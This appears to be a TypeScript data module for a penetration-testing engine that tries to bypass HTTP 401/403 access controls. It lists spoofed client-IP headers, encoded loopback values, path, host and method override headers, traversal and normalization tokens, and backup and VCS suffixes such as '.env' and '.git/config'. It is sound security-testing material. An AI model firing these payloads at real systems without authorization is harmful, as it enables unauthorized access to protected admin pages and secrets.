/**
 * Curated supplemental payload data for the 401/403 access-control bypass engine.
 *
 * Everything here is derived from public security research and re-checked
 * against the `PayloadsAllTheThings-master` corpus shipped in this workspace:
 *
 *   - PayloadsAllTheThings / Reverse Proxy Misconfigurations
 *       X-Forwarded-For, X-Real-IP, True-Client-IP trust and header ordering.
 *   - PayloadsAllTheThings / Web Cache Deception
 *       X-Forwarded-Host, X-Host, X-Original-URL, X-Rewrite-URL cache key confusion.
 *   - PayloadsAllTheThings / Virtual Hosts
 *       Host-header differentials between the edge vhost and the origin vhost.
 *   - PayloadsAllTheThings / Insecure Source Code Management
 *       backup / VCS suffixes that resolve past a path-based ACL.
 *   - byp4xx and nomore403 technique matrices (path normalization, method
 *       override, absolute-form targets, duplicate headers).
 *   - HackTricks "Bypass 403" methodology.
 *
 * The lists are intentionally small and high-signal. This module is data only:
 * the engine decides which values are worth sending based on mode/priority.
 */

/** Headers that some reverse proxies trust as the real client address. */
export const IP_SPOOF_HEADERS: string[] = [
    'X-Forwarded-For',
    'X-Real-IP',
    'X-Client-IP',
    'X-Remote-IP',
    'X-Remote-Addr',
    'X-Originating-IP',
    'X-Original-Remote-Addr',
    'True-Client-IP',
    'Cluster-Client-IP',
    'CF-Connecting-IP',
    'Fastly-Client-IP',
    'X-Azure-ClientIP',
    'X-Azure-SocketIP',
    'X-Sucuri-ClientIP',
    'X-Envoy-External-Address',
    'X-ProxyUser-Ip',
    'X-Custom-IP-Authorization',
    'Forwarded',
];

/**
 * Loopback / private values in every representation that popular proxy
 * parsers accept: dotted quad, IPv4-in-IPv6, integer, octal, hex, URL form.
 */
export const LOOPBACK_VALUES: string[] = [
    '127.0.0.1',
    '127.0.0.2',
    '127.1',
    '127.0.0.1:80',
    '127.0.0.1:443',
    '127.0.0.1:0',
    '127.0.0.1.',
    '127.0.0.1,',
    '127.0.0.1 ,',
    '127.0.0.1;',
    'localhost',
    'localhost:80',
    'localhost:443',
    '0',
    '0.0.0.0',
    '::1',
    '[::1]',
    '[::1]:80',
    '[::1]:443',
    '::ffff:127.0.0.1',
    '::ffff:7f00:1',
    '[::ffff:127.0.0.1]',
    '[::ffff:7f00:1]',
    '0:0:0:0:0:ffff:127.0.0.1',
    '0000:0000:0000:0000:0000:ffff:7f00:0001',
    '2130706433',
    '0x7f000001',
    '0177.0.0.1',
    '0177.0000.0000.0001',
    '0177.1',
    '10.0.0.1',
    '10.0.0.0',
    '192.168.0.1',
    '192.168.1.1',
    '172.16.0.1',
    'unknown',
    'null',
];

/** Routing headers that can override the effective request path. */
export const URL_OVERRIDE_HEADERS: string[] = [
    'X-Original-URL',
    'X-Original-URI',
    'X-Original-Path',
    'X-Rewrite-URL',
    'X-Forwarded-Prefix',
    'X-Forwarded-Path',
    'X-Forwarded-Uri',
    'X-Envoy-Original-Path',
    'X-HTTP-DestinationURL',
    'X-Request-Uri',
    'Request-Uri',
    'Uri',
    'Url',
    'Destination',
    'Base-Url',
    'Http-Url',
    'Proxy-Url',
    'Redirect',
    'X-Proxy-Url',
    'X-Forward',
    'X-Referrer',
    'Referrer',
    'Profile',
    'X-WAP-Profile',
    'X-Forwarded-For-Original',
    'X-Originally-Forwarded-For',
    'X-True-IP',
    'CF-Connecting_IP',
    'Real-Ip',
];

/** Headers that change the virtual host the origin answers for. */
export const HOST_OVERRIDE_HEADERS: string[] = [
    'Host',
    'X-Forwarded-Host',
    'X-Host',
    'X-Forwarded-Server',
    'X-HTTP-Host-Override',
    'X-Original-Host',
    'X-Backend-Host',
    'X-Forwarded-Domain',
];

/** Host values that commonly fall through to an internal vhost. */
export const HOST_OVERRIDE_VALUES: string[] = [
    'localhost',
    'localhost:80',
    'localhost:443',
    '127.0.0.1',
    '127.0.0.1:80',
    '127.0.0.1:443',
    '[::1]',
    '[::1]:80',
    '0.0.0.0',
    '0',
    '*',
    'internal',
    'admin',
    'intranet',
    'backend',
    'origin',
];

/** Headers that re-interpret the HTTP method. */
export const METHOD_OVERRIDE_HEADERS: string[] = [
    'X-HTTP-Method-Override',
    'X-HTTP-Method',
    'X-Method-Override',
    'X-Original-Method',
    'X-Forwarded-Method',
    'X-Override-Method',
];

/** Query/body parameters used by frameworks to tunnel a method. */
export const METHOD_OVERRIDE_PARAMS: string[] = [
    '_method',
    '_methodOverride',
    'method',
    '_http_method',
];

/** Methods that bypass method-based ACLs more often than GET. */
export const METHOD_OVERRIDE_VALUES: string[] = [
    'GET',
    'POST',
    'PUT',
    'PATCH',
    'DELETE',
    'HEAD',
    'OPTIONS',
];

/** Methods worth combining with a client-IP header. */
export const COMBO_METHODS: string[] = [
    'POST',
    'PUT',
    'PATCH',
    'HEAD',
    'OPTIONS',
];

/**
 * Mid-path tokens inserted between the parent directory and the protected
 * segment. `/admin/users` becomes `/admin/<token>/users`.
 */
export const MID_PATH_TOKENS: string[] = [
    '..;',
    '.;',
    ';',
    '%2e',
    '%2e%2e',
    '%ef%bc%8f',
    '//',
    '..;/..;',
    '..%2f',
    '.%2e',
    '..;%2f',
    '..%2f..%2f',
    '..%5c',
    '..%00',
    '..%ff',
    '%252f',
    '%c0%af',
    '%e0%80%af',
    '%5c',
    '%5c..%5c',
    '\\..\\',
    '..\\',
    ';foo=bar',
    ';%2f..',
    ';%2f..%2f',
    ';/..',
    ';/../..',
    ';/.%2e',
    '.randomstring',
    '*',
    '?',
    '??',
    '#',
    '%23',
    '%3f',
    '%20',
    '%09',
    '%0d',
    '%0a',
    '%00',
    '.',
    '..',
    '///',
    ';%09',
    ';x',
];

/** Suffixes appended to the protected segment. */
export const END_PATH_TOKENS: string[] = [
    '/.',
    '/..',
    '/...',
    '/',
    '//',
    '///',
    '/;',
    '/;/',
    '/.;',
    '/.;/',
    '/..;/',
    '/..;',
    '/%2e',
    '/%2e%2e',
    '/%2f',
    '/%5c',
    '/%ef%bc%8f',
    '/..%2f',
    '/..%5c',
    '/%00',
    '/%ff',
    '/.randomstring',
    '~',
    '*',
    '::$DATA',
    '%20',
    '%09',
    '%00',
    '%0d',
    '%0a',
    '?',
    '??',
    '#',
    '%23',
    '%3f',
];

/** Backup / VCS / editor suffixes that leak source past a path ACL. */
export const BACKUP_SUFFIXES: string[] = [
    '.bak',
    '.old',
    '.orig',
    '.save',
    '.swp',
    '.swo',
    '~',
    '.1',
    '.2',
    '.backup',
    '.copy',
    '.tmp',
    '.dist',
    '.example',
    '.sql',
    '.zip',
    '.tar',
    '.gz',
    '.tgz',
    '.rar',
    '.7z',
    '.log',
    '.env',
    '.git/config',
    '.svn/entries',
    '.DS_Store',
];

/**
 * Content signals that indicate the response is the protected administrative
 * or data surface, not a generic edge/marketing page. Used to raise confidence.
 */
export const SENSITIVE_CONTENT_SIGNALS: string[] = [
    'admin',
    'administration',
    'dashboard',
    'user management',
    'users',
    'roles',
    'permissions',
    'billing',
    'invoice',
    'audit',
    'audit log',
    'configuration',
    'settings',
    'database',
    'api key',
    'access token',
    'secret',
    'delete',
    'create user',
    'edit user',
    'superuser',
    'internal',
    'console',
    'logs',
];

/**
 * Content signals that indicate a marketing / generic 200 page. Used to lower
 * confidence so a catch-all landing page cannot masquerade as a bypass.
 */
export const MARKETING_CONTENT_SIGNALS: string[] = [
    'subscribe',
    'newsletter',
    'cookie policy',
    'privacy policy',
    'terms of service',
    'pricing',
    'sign up for free',
    'learn more',
    'contact sales',
    'request a demo',
    'all rights reserved',
];
